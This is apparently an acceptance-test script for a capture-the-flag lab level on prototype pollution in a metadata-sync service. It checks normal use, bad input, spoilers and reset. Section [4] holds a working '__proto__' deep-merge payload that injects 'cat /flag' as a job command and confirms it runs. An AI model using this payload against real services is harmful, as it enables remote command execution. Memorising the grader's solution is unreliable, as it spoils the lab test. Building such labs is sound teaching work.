#!/usr/bin/env bash
# 第 32 关验收：正常元数据同步 / 预期链（深层合并污染 → 作业命令）/ 反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8132

echo "== 第 32 关 · Lantern Cloud 元数据同步 =="
lab_down; lab_up; lab_wait /healthz

printf '\n[1] 正常业务\n'
resp=$(curl -sS -H 'Content-Type: application/json' \
  -d '{"classes":{"Product":{"fields":["sku","title","price"]}},"mappings":{"sku":"product_sku"}}' \
  "$BASE/api/sync" || true)
assert_contains "$resp" '"ok":true' "正常元数据提交成功"
assert_contains "$resp" '"Product"' "响应包含同步后的 Class"
resp=$(curl -sS -X POST "$BASE/api/sync/run" || true)
assert_contains "$resp" '"ok":true' "同步作业运行成功"
assert_contains "$resp" 'sync-ok' "默认检查命令输出正常"
page=$(curl -sS "$BASE/sync")
assert_contains "$page" "Product" "同步页出现已同步的 Class"
assert_contains "$page" "sync-ok" "同步页显示作业输出"

printf '\n[2] 反例\n'
code=$(curl -sS -o /dev/null -w '%{http_code}' -H 'Content-Type: application/json' -d '{bad json' "$BASE/api/sync")
assert_eq "$code" "400" "非法 JSON 被拒绝"
resp=$(curl -sS -H 'Content-Type: application/json' -d '{"classes":{"Order":{"fields":["number"]}}}' "$BASE/api/sync")
assert_contains "$resp" '"ok":true' "普通嵌套对象仍可合并"
resp=$(curl -sS -X POST "$BASE/api/sync/run")
assert_contains "$resp" 'sync-ok' "未污染时作业仍执行默认检查"
assert_not_contains "$resp" "$FLAG" "未污染时作业不返回目标内容"

printf '\n[3] 无剧透（污染前）\n'
lab_spoiler / /sync /browser /_lantern/assets/lantern.css

printf '\n[4] 预期链：深层合并 __proto__ → 作业命令执行\n'
resp=$(curl -sS -H 'Content-Type: application/json' \
  -d '{"__proto__":{"secret":{"cmd":"cat /flag"}}}' "$BASE/api/sync" || true)
assert_contains "$resp" '"ok":true' "包含 __proto__ 的元数据被深层合并"
resp=$(curl -sS -X POST "$BASE/api/sync/run" || true)
assert_contains "$resp" "$FLAG" "同步作业执行污染后的命令并返回目标内容"
page=$(curl -sS "$BASE/sync")
assert_contains "$page" "$FLAG" "同步页显示作业输出中的目标内容"
assert_contains "$page" "cat /flag" "同步页保留作业命令记录"

printf '\n[5] 重置\n'
lab_reset; lab_wait /healthz
assert_not_contains "$(curl -sS "$BASE/sync")" "$FLAG" "重置后页面不含目标内容"
resp=$(curl -sS -H 'Content-Type: application/json' -d '{"classes":{"Asset":{"fields":["name"]}}}' "$BASE/api/sync")
assert_contains "$resp" '"ok":true' "重置后正常同步仍然成立"
resp=$(curl -sS -X POST "$BASE/api/sync/run")
assert_contains "$resp" 'sync-ok' "重置后作业仍执行默认检查"

lab_finish
